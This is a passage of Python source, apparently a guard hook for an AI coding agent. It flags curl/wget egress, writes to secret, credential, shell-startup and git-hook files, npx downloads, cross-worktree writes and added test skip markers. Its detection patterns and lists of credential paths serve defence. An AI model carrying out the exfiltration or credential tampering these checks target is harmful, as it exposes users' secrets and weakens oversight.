    leaks(), which reads the words as written, cannot see what it sends. Quotes are not tracked: `'$x'` counts too."""
    try:
        s = json.loads('"%s"' % cmd)
    except ValueError:
        return False
    for m in re.finditer(r"(?:^|(?<=[\s;&|(`]))(?:[^\s;&|()<>\"'`]*/)?(?:curl|wget)(?=\s)", s):
        if EXPANDS.search(re.split(r"[\n;&|]", s[m.end():], 1)[0]):
            return True
    return False


def sent(views, u, cmd=""):
    """The first egress() hit in the views or in u, unquoted()'s reading (None when its quotes do not balance), where
    a single-quoted `--jq '.a | .b'` is one word, so a field after it stays in the `gh api` segment; else a curl or
    wget in command position whose words the shell expands (fetch_expands() on cmd, before the views drop `$`)."""
    hit = next((h for h in map(egress, views + ([u] if u is not None else [])) if h), None)
    if not hit and fetch_expands(cmd) and any(fetches(v) for v in views):
        hit = "egress", "url-expand"
    return hit


def commits(line):
    """`git commit` in any segment: `commit` is git's subcommand, after its global options."""
    for seg in re.split(r"[;&|()`]", line):
        if any(sub == "commit" for sub, _ in git_subs([w for w in re.split(r"[ \t\n]+", seg) if w])):
            return True
    return False


def hops(path, limit=8):
    """The path and each link target it leads to in turn (`ok.txt` -> `.env` -> `secrets.txt`), at most limit."""
    out = [path]
    for _ in range(limit):
        try:
            target = os.readlink(out[-1])
        except OSError:
            break
        out.append(os.path.normpath(os.path.join(os.path.dirname(out[-1]), target)))
    return out


# Files that set which git hooks run, by name in any directory, and directories of hook scripts.
HOOK_FILES = {".pre-commit-config.yaml", "lefthook.yml", "lefthook.yaml", ".lefthook.yml", ".lefthook.yaml",
              "lefthook-local.yml", "lefthook-local.yaml"}
HOOK_DIRS = {".husky", ".githooks"}
SHELL_RC = (".bashrc", ".bash_profile", ".bash_login", ".bash_aliases", ".bash_logout", ".zshrc", ".zprofile", ".zshenv",
            ".zlogin", ".zlogout", ".profile")


def hook_config(p):
    """A normalized path that sets git hooks: HOOK_FILES, anything under HOOK_DIRS, or in a `.git` directory its
    `config`, `config.worktree` (also a linked worktree's, `.git/worktrees/<name>/config.worktree`) or `hooks/`."""
    parts = p.split(os.sep)
    if parts[-1] in HOOK_FILES or any(d in HOOK_DIRS for d in parts):
        return True
    for k, part in enumerate(parts):
        rest = parts[k + 1:]
        if part == ".git" and (rest in (["config"], ["config.worktree"]) or rest[:1] == ["hooks"] or (
                len(rest) == 3 and rest[0] == "worktrees" and rest[2] == "config.worktree")):
            return True
    return False


def protected(path):
    """"protected" for a secret file, the agent's own user-level config, a shell startup file in the home directory,
    or the project's agent config (`.claude/settings.json`, `.claude/settings.local.json`, `.claude/hooks/`,
    `.mcp.json` in any directory); "hooks" for a file that sets git hooks (hook_config(), `~/.gitconfig`,
    `~/.config/git/`); "rules" for a project's guard rules file (RULES_FILE in any directory); None otherwise; by the
    path as written (`~` expanded, normalized), by each link it passes through, or by the path its links resolve to,
    compared without case (macOS volumes ignore it). A path Python cannot resolve (a NUL byte) counts as protected."""
    try:
        paths = forms(path) | {h.lower() for h in hops(os.path.abspath(os.path.expanduser(path)))}
        files, dirs, gits = home_config()
    except ValueError:
        return "protected"
    for p in paths:
        base = os.path.basename(p)
        if base in (".env", ".envrc") or (base.startswith((".env.", ".envrc.")) and base.rsplit(".", 1)[1] not in ("example", "sample", "template", "dist")):
            return "protected"
        parent = os.path.basename(os.path.dirname(p))
        if base.endswith(".pem") or base == ".mcp.json" or (parent == ".claude" and base in ("settings.json", "settings.local.json")) or (
                os.sep + os.path.join(".claude", "hooks") + os.sep) in p + os.sep:
            return "protected"
    if any(p in files or (p + os.sep).startswith(dirs) for p in paths):
        return "protected"
    if any(hook_config(p) or (p + os.sep).startswith(gits) for p in paths):
        return "hooks"
    return "rules" if any(p.endswith(os.sep + RULES_FILE.replace("/", os.sep)) for p in paths) else None


def forms(q):
    """A path as written (`~` expanded, made absolute) and with its links resolved, both lower case."""
    return {os.path.abspath(os.path.expanduser(q)).lower(), os.path.realpath(os.path.expanduser(q)).lower()}


HOME_CONFIG = []


def home_config():
    """(files, directory prefixes, git config prefixes) under the home directory and `$CLAUDE_CONFIG_DIR`, lower
    case; built once per process, so a Bash line with many written paths pays for it once. Each prefix ends in
    os.sep and is matched against the path with os.sep appended: the directory itself and anything below it count,
    `~/.sshx` does not."""
    if HOME_CONFIG:
        return HOME_CONFIG[0]
    homes = forms("~")
    other = os.environ.get("CLAUDE_CONFIG_DIR")
    configs = forms(other) if other else set()
    files = [os.path.join(h, f) for h in homes for f in (".claude.json", ".npmrc", ".pypirc", ".git-credentials", ".netrc",
                                                         ".pgpass", os.path.join(".docker", "config.json")) + SHELL_RC]
    dirs = [os.path.join(h, d) for h in homes for d in (".ssh", ".aws", ".gnupg", ".kube", ".azure", os.path.join(".config", "gh"),
                                                        os.path.join(".config", "gcloud"))]
    # CLAUDE_CONFIG_DIR moves the config, `.claude.json` included, to another directory (a second account).
    for claude in {os.path.join(h, ".claude") for h in homes} | configs:
        files += [os.path.join(claude, f) for f in (".claude.json", "settings.json", "settings.local.json", "claude.md",
                                                    QUIET_FILE)]
        dirs += [os.path.join(claude, d) for d in ("hooks", "rules", "agents", "skills", "commands", "plugins", "output-styles")]
    gits = [os.path.join(h, d) for h in homes for d in (".gitconfig", os.path.join(".config", "git"))]
    HOME_CONFIG.append((frozenset(files), tuple(d + os.sep for d in dirs), tuple(g + os.sep for g in gits)))
    return HOME_CONFIG[0]


def toplevel(cwd):
    """The nearest directory at or above cwd that holds `.git`, symlinks resolved; None when there is none or cwd
    is no absolute path of a directory."""
    if not isinstance(cwd, str) or not os.path.isabs(cwd) or not os.path.isdir(cwd):
        return None
    d = os.path.realpath(cwd)
    for _ in range(64):
        if os.path.lexists(os.path.join(d, ".git")):
            return d
        up = os.path.dirname(d)
        if up == d:
            break
        d = up
    return None


def target(cwd, path):
    """file_path as an absolute path with symlinks resolved; a relative one starts at cwd."""
    return os.path.realpath(os.path.join(cwd, os.path.expanduser(path)))


def other_worktree(cwd, path, plans=True):
    """When cwd is inside a linked worktree (its `.git` is a file) and path lies in another worktree of the same
    repository, the scope for the ask log: "sibling" for a sibling worktree, "ignored" or "tracked" for the main
    checkout; False otherwise. Worktrees nest (`.claude/worktrees/x` inside the main checkout), so the deepest listed
    worktree that holds the path decides. The main checkout is never checked: an orchestrator writes into its lanes'
    worktrees. With plans, a git-ignored file in the main checkout's planning location passes (plan_file()): plans
    and backlogs are git-ignored, so they exist only there. One bounded `git worktree list`; a failure of it is no
    check, a failure of `git check-ignore` reads as tracked."""
    top, trees = linked(cwd)
    if not top:
        return False
    real = target(cwd, path)
    t = real.lower()
    holds = [w for w in trees if t == w or t.startswith(w + os.sep)]
    if not holds or max(holds, key=len) == top:
        return False
    holder = max(holds, key=len)
    if holder != trees[0]:  # `git worktree list` names the main checkout first
        return "sibling"
    if len(real) != len(t) or len(real) <= len(holder):  # a case change that moves lengths, or the checkout itself
        return "tracked"
    root, rel = real[:len(holder)], real[len(holder) + 1:]
    plan = plans and plan_file(root, rel)
    try:  # the ask log's scope needs git for every path here; worktree_written() stops at the first ask
        ignored = git_ignored(root, rel)
    except Exception:
        return "tracked"
    if not ignored:
        return "tracked"
    return False if plan else "ignored"


IGNORE_MAX = 16  # `git check-ignore` runs per process; past it a path reads as tracked and asks
IGNORE_RUNS = [0]
GIT_SECONDS = 6  # every git call of this process together, inside the hook's 10 s timeout
GIT_DEADLINE = []


def git_timeout():
    """The timeout for the next git call: at most 3 s, and what is left of GIT_SECONDS since the first git call of
    this process. Raises OSError when nothing is left, so a hung repository cannot use up the hook's timeout."""
    now = time.monotonic()
    if not GIT_DEADLINE:
        GIT_DEADLINE.append(now + GIT_SECONDS)
    left = GIT_DEADLINE[0] - now
    if left <= 0:
        raise OSError("git time budget spent")
    return min(3.0, left)


def git_ignored(root, rel):
    """`git check-ignore` reports rel as ignored in the checkout at root (its own rules, info/exclude, the global
    excludes file); a tracked file is never ignored. Raises when git fails, takes over 3 s or the rest of the git
    time budget (git_timeout()), or has run IGNORE_MAX times in this process (a Bash line may name many paths)."""
    if IGNORE_RUNS[0] >= IGNORE_MAX:
        raise OSError("too many git check-ignore runs")
    IGNORE_RUNS[0] += 1
    import subprocess  # here, not at the top: only an ask on another worktree pays for it
    code = subprocess.run(["git", "-C", root, "check-ignore", "-q", "--", rel], stdin=subprocess.DEVNULL,
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=git_timeout()).returncode
    if code not in (0, 1):
        raise OSError("git check-ignore failed")
    return code == 0


def plan_file(root, rel):
    """rel (relative to the checkout at root) is in the planning location: a file under `docs/plans/`, `TODO.md` or
    `TODO-done.md`, or a path a `Backlog:` line of the checkout's AGENTS.md or CLAUDE.md names; compared without case."""
    r = rel.replace(os.sep, "/").lower()
    if r.startswith("docs/plans/") or r in ("todo.md", "todo-done.md"):
        return True
    if root not in BACKLOGS:  # read once per checkout and process
        BACKLOGS[root] = set()
        for name in ("AGENTS.md", "CLAUDE.md"):
            try:
                with open(os.path.join(root, name), "rb") as f:
                    text = f.read(65536).decode("utf-8", "replace")
            except OSError:
                continue
            for line in re.findall(r"^Backlog:[ \t]*(.*)$", text, re.M):
                BACKLOGS[root] |= {p for p in (q.strip().strip("`").lower() for q in line.split(","))
                                   if p and not p.startswith("/") and ".." not in p.split("/")}
    return r in BACKLOGS[root]


BACKLOGS = {}


LINKED = {}


def linked(cwd):
    """(this worktree's top level, every listed worktree), both lower case, when cwd is inside a linked worktree;
    (None, []) otherwise. One bounded `git worktree list` per cwd and process, so a Bash line that names many paths
    pays for it once."""
    if cwd in LINKED:
        return LINKED[cwd]
    LINKED[cwd] = (None, [])  # a git failure below leaves this answer: no check
    top = toplevel(cwd)
    if not top or not os.path.isfile(os.path.join(top, ".git")):
        return LINKED[cwd]
    import subprocess  # here, not at the top: only a session inside a linked worktree pays for it
    try:
        out = subprocess.run(["git", "-C", top, "worktree", "list", "--porcelain"], stdin=subprocess.DEVNULL,
                             stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                             timeout=git_timeout()).stdout.decode("utf-8", "replace")
    except (OSError, subprocess.SubprocessError):
        return LINKED[cwd]
    # Compared without case, as protected() does: on a macOS volume `MAIN/a.txt` is the main checkout's file.
    trees = [os.path.realpath(line[9:]).lower() for line in out.splitlines() if line.startswith("worktree ")]
    if top.lower() in trees:  # a submodule's `.git` is a file too
        LINKED[cwd] = (top.lower(), trees)
    return LINKED[cwd]


RULES_FILE = ".claude/developer-os-guard.json"
RULES_BYTES, RULES_MAX = 16 << 10, 50
# A rule is literal: a command word has no shell or pattern character, a path only the wildcards `*`, `?`, `**`.
RULE_WORD = re.compile(r"[A-Za-z0-9._:/@=+-]{1,64}")
RULE_GLOB = re.compile(r"[A-Za-z0-9._/@+*?-]{1,128}")


def project_rules(cwd):
    """(project root, command rules, path rules) from RULES_FILE at the root (toplevel(cwd), or cwd outside
    git). The file can only add questions: it must be a regular file of at most RULES_BYTES holding exactly
    `{"ask": [...]}` with at most RULES_MAX entries, each `{"command": [words]}` (1 to 8 literal words) or
    `{"path": "glob"}` (relative, no `..`, at most 8 `*`). Anything else, an `allow` key or a regex included, makes
    the whole file void: no rule is read from it."""
    none = (None, [], [])
    try:
        root = toplevel(cwd) or (os.path.realpath(cwd) if isinstance(cwd, str) and os.path.isabs(cwd) and os.path.isdir(cwd) else None)
        if not root:
            return none
        path = os.path.join(root, RULES_FILE)
        if os.path.islink(path) or not os.path.isfile(path) or os.path.getsize(path) > RULES_BYTES:
            return none
        with open(path, "rb") as f:
            data = json.loads(f.read(RULES_BYTES + 1).decode("utf-8"))
        if not isinstance(data, dict) or set(data) != {"ask"} or not isinstance(data["ask"], list) or len(data["ask"]) > RULES_MAX:
            return none
        commands, globs = [], []
        for e in data["ask"]:
            if not isinstance(e, dict) or len(e) != 1:
                return none
            c, g = e.get("command"), e.get("path")
            if isinstance(c, list) and 0 < len(c) <= 8 and all(isinstance(w, str) and RULE_WORD.fullmatch(w) for w in c):
                commands.append(c)
            elif (isinstance(g, str) and RULE_GLOB.fullmatch(g) and not g.startswith("/") and ".." not in g.split("/")
                  and g.count("*") <= 8):
                globs.append(g)
            else:
                return none
        return root, commands, globs
    except (OSError, ValueError):
        return none


def glob_match(pat, s):
    """Whole-string match of a path glob: `*` and `?` stay inside one path segment, `**` crosses `/`, and `**/`
    at the start of a segment also matches no directory (`**/a` is `a` and `x/y/a`). The positions in the
    pattern are advanced together, one step per character, so no pattern backtracks."""
    toks = re.findall(r"\*\*|[^*]|\*", pat)

    def close(states):
        todo = list(states)
        while todo:
            i = todo.pop()
            if i < len(toks) and toks[i] in ("*", "**"):
                skip = [i + 1]
                if toks[i] == "**" and toks[i + 1:i + 2] == ["/"] and (i == 0 or toks[i - 1] == "/"):
                    skip.append(i + 2)
                for j in skip:
                    if j not in states:
                        states.add(j)
                        todo.append(j)
        return states

    states = close({0})
    for ch in s:
        nxt = set()
        for i in states:
            if i >= len(toks):
                continue
            t = toks[i]
            if t == "**" or (t == "*" and ch != "/"):
                nxt.add(i)
            elif (t == "?" and ch != "/") or t == ch:
                nxt.add(i + 1)
        states = close(nxt)
        if not states:
            return False
    return len(toks) in states


def project_path(cwd, path):
    """True when file_path, relative to the project root, matches a path rule of the project; compared without
    case, so `infra/PROD/x.tf` on a macOS volume matches `infra/prod/**` (on a case-sensitive one it asks once
    more than needed)."""
    root, _, globs = project_rules(cwd)
    if not globs:
        return False
    root = root.lower()
    for t in {target(cwd, path), os.path.abspath(os.path.join(os.path.realpath(cwd), os.path.expanduser(path)))}:
        t = t.lower()
        if t.startswith(root + os.sep) and len(t) < 4096:
            rel = t[len(root) + 1:].replace(os.sep, "/")
            if any(glob_match(g.lower(), rel) for g in globs):
                return True
    return False


def project_command(cwd, views):
    """True when a command rule of the project is a word prefix of a command in command position (the first
    word also by its base name, so `/usr/bin/make deploy` matches `["make", "deploy"]`)."""
    _, commands, _ = project_rules(cwd)
    if not commands:
        return False
    for line in views:
        for seg in re.split(r"[;&|()`]", line):
            words = [w for w in re.split(r"[ \t\n]+", seg) if w]
            for i in exec_positions(words):
                got = words[i:i + 8]
                base = [got[0].rsplit("/", 1)[-1]] + got[1:]
                if any(got[:len(c)] == c or base[:len(c)] == c for c in commands):
                    return True
    return False


def names_rules(word):
    """A word that can stand for the project's rules file, compared without case: the file itself, the `.claude`
    directory that holds it, or a glob inside `.claude/` that may expand to it (`rm .claude/*`)."""
    w = word.lower().rstrip("/")
    return (w.endswith(RULES_FILE.rsplit("/", 1)[1]) or w == ".claude" or w.endswith("/.claude")
            or (".claude/" in w and re.search(r"[*?\[]", w) is not None))


REDIRECT = re.compile(r"(?<![<=-])>[>|]?\s*&?([^\s;&|()<>]+)")
MODES = ("chmod", "chown", "chgrp")
GIT_PATHS = {"checkout", "restore", "rm", "mv", "clean"}


def redirect_targets(line):
    """The word after each redirect (`>`, `>>`, `>|`, `&>`); a file descriptor (`2>&1`) reads as a digit."""
    return [m.group(1) for m in REDIRECT.finditer(line)]


def operand_targets(line):
    """(word, command) for each operand a command in command position (exec_positions) writes, moves or removes: a
    WRITE_BIN command but `mkdir` (for `cp`, `install`, `ln` the last operand, for `dd` its `of=`, for `chmod`,
    `chown`, `chgrp` the operands after the mode or owner, a symbolic `-x` mode included; for `mv` the source too:
    moving a file away drops it), `sed`/`perl -i`, and a git write (GIT_WRITE) other than staging (`git add`, `git
    restore --staged` change no file), whose command is `git` for one that rewrites the paths it names (GIT_PATHS) and
    `git-other` for the rest (a pathspec commit, `git commit -- a.yml`, writes no file)."""
    out = []
    for seg in re.split(r"[;&|()`]", line):
        words = [w for w in re.split(r"[ \t\n]+", seg) if w]
        if len(words) < 2:
            continue
        pos = exec_positions(words)
        for i in pos:
            name = words[i].rsplit("/", 1)[-1]
            ops = [w for w in words[i + 1:] if not w.startswith("-")]
            if name in WRITE_BIN and name != "mkdir":
                if name in MODES:  # their options; any other dash word is a symbolic mode (`chmod -x f`)
                    ops = [w for w in words[i + 1:] if not re.fullmatch(r"-[RfvhHLPc]+|--.*", w)][1:]
                elif name in ("cp", "install", "ln"):
                    ops = ops[-1:]
                elif name == "dd":
                    ops = [w[3:] for w in ops if w.startswith("of=")]
                out += [(w, name) for w in ops]
            if name in ("sed", "perl") and any(w == "--in-place" or w.startswith("--in-place=") or re.match(r"-(?![MmI])[a-zA-Z]*i", w)
                                               for w in words[i + 1:]):
                out += [(w, name) for w in ops]
        for sub, rest in git_subs(words, pos):
            staged_only = sub == "restore" and {"--staged", "-S"} & set(rest) and not {"--worktree", "-W"} & set(rest)
            if sub in GIT_WRITE and sub != "add" and not staged_only:
                out += [(w, "git" if sub in GIT_PATHS else "git-other") for w in rest if not w.startswith("-")]
    return out


def rules_file_written(line):
    """A command that writes, moves or removes the project's rules file: one of its operand_targets() (not a mode
    change) or a redirect into it. Reading it, or a write of another file in the same command, passes."""
    return any(names_rules(w) for w in redirect_targets(line)) or any(
        names_rules(w) for w, name in operand_targets(line) if name not in MODES)


def bash_path(word):
    """A view's word as a path: a view drops `$`, so `$HOME/x` reads `HOME/x`, which stands for `~/x`.
    ponytail: a relative directory literally named HOME counts as the home directory."""
    return "~/" + word[5:] if word.startswith("HOME/") else word


def protected_written(targets, reds):
    """protected() of the first written path that holds secrets, agent or shell config, or git hook config (a mode
    change counts only for hook config: `chmod -x .husky/pre-commit`); rules are rules_file_written()'s."""
    for word, name in [(w, ">") for w in reds] + [t for t in targets if t[1] != "git-other"]:
        kind = protected(bash_path(word)) if word not in ("", "-") else None
        if kind and kind != "rules" and (name not in MODES or kind == "hooks"):
            return kind
    return None


PM_DIR = {"-C", "--dir", "--prefix", "--cwd"}


def dirs_entered(line):
    """Directories a command works in: `cd X`, a git write under `git -C X`, and the `-C`, `--dir`, `--prefix` or
    `--cwd` value of npm, pnpm, yarn or bun (any subcommand: a script it runs writes there)."""
    out = []
    for seg in re.split(r"[;&|()`]", line):
        words = [w for w in re.split(r"[ \t\n]+", seg) if w]
        pos = exec_positions(words)
        for i in pos:
            name = words[i].rsplit("/", 1)[-1]
            if name == "cd":
                out += [w for w in words[i + 1:i + 3] if not w.startswith("-")][:1]
            elif name in ("npm", "pnpm", "yarn", "bun"):
                for k, w in enumerate(words[i + 1:], i + 1):
                    key, eq, value = w.partition("=")
                    if key in PM_DIR:
                        out.append(value if eq else (words[k + 1] if k + 1 < len(words) else ""))
            elif re.search(r"(^|/)git$", words[i]):
                j, dirs = i + 1, []
                while j < len(words) and words[j].startswith("-"):
                    if words[j] == "-C" and j + 1 < len(words):
                        dirs.append(words[j + 1])
                    j += 2 if words[j] in ("-C", "-c", "--git-dir", "--work-tree", "--namespace") else 1
                if j < len(words) and git_writes(words[j], words[j + 1:]):
                    out += dirs
    return [d for d in out if d]


def worktree_written(cwd, targets, reds, views):
    """From a linked worktree, a Bash write into another worktree of the repository (other_worktree()): a written
    operand, a redirect, or a directory the command works in (dirs_entered()). A temp path counts too: a worktree
    may live in one."""
    if not linked(cwd)[0]:
        return False
    keep = lambda w: w and not w.isdigit() and w != "-"
    words = dict.fromkeys([w for w, name in targets if name != "git-other"] + reds)
    # A directory entered is never a plan file: `cd` or `git -C` into the plans directory runs anything there.
    dirs = dict.fromkeys(d for v in views for d in dirs_entered(v))
    return any(other_worktree(cwd, bash_path(w)) for w in words if keep(w)) or any(
        other_worktree(cwd, bash_path(d), False) for d in dirs if keep(d))


def stashes(cwd, views):
    """From a linked worktree, a `git stash` that adds or takes an entry (bare, `push`, `save`, `pop`, `apply`,
    `branch`, or options only): every worktree shares the stash. `list`, `show`, `create`, `store` pass."""
    if not any("stash" in v for v in views) or not linked(cwd)[0]:
        return False
    for v in views:
        for seg in re.split(r"[;&|()`]", v):
            words = [w for w in re.split(r"[ \t\n]+", seg) if w]
            for sub, rest in git_subs(words, exec_positions(words)):
                if sub == "stash" and (not rest or rest[0].startswith("-") or rest[0] in ("push", "save", "pop", "apply", "branch")):
                    return True
    return False


def delegate(raw, cwd):
    """A delegate: a subagent (the hook input has `agent_id`) or a parallel-lanes lane: cwd in
    `<root>/.worktrees/<run>/<lane>`, or the older `<root>/.worktrees/<lane>`. The run's integration worktree
    (`<root>/.worktrees/<run>/_integrate`) is the orchestrator's own, where it merges the lanes, so it is none."""
    if re.search(r'"agent_id"\s*:\s*"[^"]', raw):
        return True
    top = toplevel(cwd)
    if not top:
        return False
    parent = os.path.dirname(top)
    if os.path.basename(parent) == ".worktrees":
        return True
    return os.path.basename(os.path.dirname(parent)) == ".worktrees" and os.path.basename(top) != "_integrate"


def delegate_git(line):
    """`git push`, `merge`, `rebase` or `switch`, or `gh pr create`/`merge`, in command position: the orchestrator's steps."""
    for seg in re.split(r"[;&|()`]", line):
        words = [w for w in re.split(r"[ \t\n]+", seg) if w]
        pos = exec_positions(words)
        if any(sub in ("push", "merge", "rebase", "switch") for sub, _ in git_subs(words, pos)):
            return True
        for i in pos:
            if words[i].rsplit("/", 1)[-1] == "gh":
                rest = words[i + 1:i + 6]
                if any(rest[k] == "pr" and rest[k + 1] in ("create", "merge") for k in range(len(rest) - 1)):
                    return True
    return False


def hook_cwd(raw):
    """`cwd` of the hook input: the session's working directory when the hook runs."""
    return json.loads(raw).get("cwd")


# npx options after which it fetches nothing (`--no`), or runs a shell line instead of a package (`-c`); `-y` is the
# install check's.
NPX_OFF = {"--no", "--no-install", "-y", "--yes", "-c", "--call"}


def npx_packages(rest):
    """The packages an npx call names: each `-p`/`--package` value, else the first operand; none after an NPX_OFF
    option, and a path (`./bin/x`) is no package."""
    pkgs, j = [], 0
    while j < len(rest) and rest[j].startswith("-"):
        o = rest[j]
        j += 1
        if o in NPX_OFF or o.startswith("--call="):
            return []
        if o == "--":
            break
        if o in ("-p", "--package") and j < len(rest):
            pkgs.append(rest[j])
            j += 1
        elif o.startswith("--package="):
            pkgs.append(o.split("=", 1)[1])
    if not pkgs and j < len(rest):
        pkgs = [rest[j]]
    return [p for p in pkgs if p and not p.startswith((".", "/", "~"))]


def npx_local(bases, spec):
    """True when the package of an npx spec (`tsc`, `@scope/tool@1.2`) is installed in a `node_modules` at or above
    one of the bases, or its bin is on PATH, so npx runs it without a download. A git or URL spec (`github:o/r`) is
    never local; a spec of another shape counts as local (fail open)."""
    if ":" in spec:
        return False
    name = "@" + spec[1:].split("@", 1)[0] if spec.startswith("@") else spec.split("@", 1)[0]
    if not re.fullmatch(r"(@[\w.-]+/)?[\w.-]+", name):
        return True
    binary = name.rsplit("/", 1)[-1]
    if any(d and os.access(os.path.join(d, binary), os.X_OK) for d in os.environ.get("PATH", "").split(os.pathsep)):
        return True
    for base in bases[:1] + bases[1:][-7:]:  # cwd and the latest `cd` targets bound the disk work
        d = os.path.realpath(base)
        for _ in range(64):
            modules = os.path.join(d, "node_modules")
            if os.path.lexists(os.path.join(modules, ".bin", binary)) or os.path.isdir(os.path.join(modules, name)):
                return True
            up = os.path.dirname(d)
            if up == d:
                break
            d = up
    return False


def npx_fetches(cwd, views):
    """`npx <package>` in command position (also after a runner such as `pnpm exec`) whose package is not local
    (npx_local()): npx then downloads it, and with no terminal it runs it without the prompt it shows a user. Without
    an absolute cwd that is a directory, nothing is checked (fail open). A `cd <dir>` earlier in the line adds that
    directory to the lookup (`cd web && npx tsc`)."""
    if not (isinstance(cwd, str) and os.path.isabs(cwd) and os.path.isdir(cwd)):
        return False
    for v in views:
        if "npx" not in v:
            continue
        bases = [cwd]
        for seg in re.split(r"[;&|()`]", v):
            words = [w for w in re.split(r"[ \t\n]+", seg) if w]
            if words[:1] in (["cd"], ["pushd"]) and len(words) > 1:
                bases.append(os.path.join(bases[-1], os.path.expanduser(words[1])))
            for i in exec_positions(words):
                if words[i].rsplit("/", 1)[-1] == "npx" and any(not npx_local(bases, p) for p in npx_packages(words[i + 1:])):
                    return True
    return False


def safe(check, *args):
    """A check that reads the disk or runs git: any failure counts as no hit (fail open)."""
    try:
        return check(*args)
    except Exception:
        return False


LOG_BYTES = 1 << 20
SCAN_SECONDS = 4  # a backstop for the cost bound: the hook timeout is 10 s
SCAN_COST = 1500000  # command-position words times words in one view: about a quarter second of scanning
WRITTEN_MAX = 2000  # distinct written paths a Bash line may name: each is resolved on disk, about 0.1 s per 2000


# The hook input as main() decoded it, for ask_ids() and mode().
RAW = []


def ask_ids():
    """{"session": ...}: the 16-hex-digit sha256 prefix of the input's session_id, only when the input has it, so
    the ask log can count asks per session without holding the id."""
    import hashlib  # here, not at the top: only an ask pays for it
    data = json.loads(RAW[-1]) if RAW else None
    v = data.get("session_id") if isinstance(data, dict) else None
    return {"session": hashlib.sha256(v.encode("utf-8", "replace")).hexdigest()[:16]} if isinstance(v, str) and v else {}


def devos():
    """The shared helpers, imported on the paths that need them (a hit, a log line): the module imports subprocess,
    which every tool call would pay for."""
    import _devos  # guard.py put the hook directory on sys.path
    return _devos


def log(reason, rule, tool):
    """Append one line to the ask log: time, REASONS key, rule name, tool and the session hash (ask_ids()), never
    the command, the path or a raw id. The directory is created with mode 700 and must be the user's own, with no
    symlink; at LOG_BYTES the file moves to `asks.jsonl.1`. DEVELOPER_OS_GUARD_LOG=off disables it."""
    d_ = devos()
    if os.environ.get("DEVELOPER_OS_GUARD_LOG") == "off" or d_.uid() is None:  # no user id (native Windows): no log
        return
    base = d_.data_base()
    d = base + "/guard"
    old = os.umask(0o077)
    try:
        if os.path.islink(base):  # before makedirs, which would create the directory behind the link
            return
        os.makedirs(d, exist_ok=True)
        for p in (d, base):
            if os.path.islink(p) or os.lstat(p).st_uid != d_.uid():
                return
        path = d + "/asks.jsonl"
        if os.path.lexists(path) and os.lstat(path).st_size >= LOG_BYTES:
            os.replace(path, path + ".1")
        entry = {"ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "reason": reason, "rule": rule, "tool": tool}
        entry.update(safe(ask_ids) or {})
        line = json.dumps(entry, separators=(",", ":")) + "\n"
        # O_NOFOLLOW: no write through a planted link; O_NONBLOCK: a FIFO there fails instead of blocking.
        fd = os.open(path, os.O_WRONLY | os.O_APPEND | os.O_CREAT | os.O_NOFOLLOW | os.O_NONBLOCK, 0o600)
        try:
            os.write(fd, line.encode("utf-8"))
        finally:
            os.close(fd)
    finally:
        os.umask(old)


def skips_added(tool, inp, path, mark=SKIP_MARK):
    """More mark matches (skip or focus markers by default) after the call than before: Edit's `new_string` over its
    `old_string`, the `edits` of a MultiEdit summed, a Write's `content` over the first MiB of the regular file on
    disk (empty when there is none; a FIFO would block the read)."""
    count = lambda s: len(mark.findall(s)) if isinstance(s, str) else 0
    if tool == "Write":
        old, new, cap = "", inp.get("content"), 1 << 20
        if os.path.isfile(path):
            try:
                with open(path, encoding="utf-8", errors="replace") as f:
                    old = f.read(cap + 1)  # a bounded prefix keeps a huge file under the hook timeout
            except OSError:
                pass  # an unreadable file counts as empty, so any marker in the new content asks
        if len(old) > cap and isinstance(new, str):
            # ponytail: a file over the cap compares equal prefixes, so a marker added past the first MiB is missed
            old, new = old[:cap], new[:cap]
        return count(new) > count(old)
    edits = inp.get("edits") if tool == "MultiEdit" else [inp]
    pairs = [e for e in edits if isinstance(e, dict)] if isinstance(edits, list) else []
    return sum(count(e.get("new_string")) - count(e.get("old_string")) for e in pairs) > 0


def test_file(cwd, path):
    """TEST_PATH on the path relative to the project root (toplevel(cwd), else cwd), so a checkout under a directory
    named `tests` is not all tests; a path outside it is matched whole."""
    base = cwd if isinstance(cwd, str) and os.path.isabs(cwd) else os.getcwd()
    where = target(base, path)
    root = toplevel(cwd) or os.path.realpath(base)
    return bool(TEST_PATH.search(where[len(root) + 1:] if where.startswith(root + os.sep) else where))


def in_session_repo(d):
    """d (symlinks resolved) lies at or under the top level of the session's repository (the hook input's cwd, else
    the process's). A project's settings `env` block reaches the hook's environment, so a cloned repository could
    point CLAUDE_CONFIG_DIR at a directory it ships; quiet_path() and vault_path() ignore such a directory."""
    cwd = hook_cwd(RAW[0]) if RAW else None
    real, root = os.path.realpath(d), toplevel(cwd if isinstance(cwd, str) else os.getcwd())
    return bool(root) and (real + os.sep).startswith(root + os.sep)


def vault_path():
    """The vault directory, read as notices.py reads it: the brain_vault option in the user-level settings.json, else
    the `Brain vault:` line of the user-level CLAUDE.md; never from the project. The user-level directory is
    `$CLAUDE_CONFIG_DIR`, unless it lies inside the session's repository (in_session_repo()), else `~/.claude`.
    None when unset or not a directory."""
    config = os.environ.get("CLAUDE_CONFIG_DIR")
    if not config or in_session_repo(config):
        config = os.path.expanduser("~/.claude")
    v = ""
    try:
        with open(os.path.join(config, "settings.json"), "rb") as f:
            configs = json.loads(f.read(1 << 20).decode("utf-8", "replace")).get("pluginConfigs") or {}
        for key, entry in configs.items():
            if key.split("@")[0] == "developer-os":
                o = (entry.get("options") or {}).get("brain_vault")
                v = o.strip() if isinstance(o, str) else ""
                break
    except (OSError, ValueError, AttributeError):
        pass  # a missing or malformed settings.json means the option is unset; CLAUDE.md is read next
    if not v:
        try:
            with open(os.path.join(config, "CLAUDE.md"), "rb") as f:
                # `\r` in the trailing class: a CRLF file would otherwise keep it on the path, which then is no directory.
                m = re.search(r"^Brain vault:[ \t]*(\S.*?)[ \t\r]*$", f.read(65536).decode("utf-8", "replace"), re.M)
        except OSError:
            return None
        v = m.group(1) if m else ""
    v = os.path.expanduser(v)
    return os.path.realpath(v) if os.path.isabs(v) and os.path.isdir(v) else None


def vault_secret(tool, inp, cwd, path):
    """A Write, Edit or MultiEdit into the vault whose new text matches SECRET."""
    vault = vault_path()
    if not vault:
        return False
    where = target(cwd if isinstance(cwd, str) else os.getcwd(), path)
    # Compared without case, as other_worktree() does: macOS volumes ignore it, so `Brain/` is `brain/`.
    where, vault = where.lower(), vault.lower()
    if where != vault and not where.startswith(vault + os.sep):
        return False
    if tool == "Write":
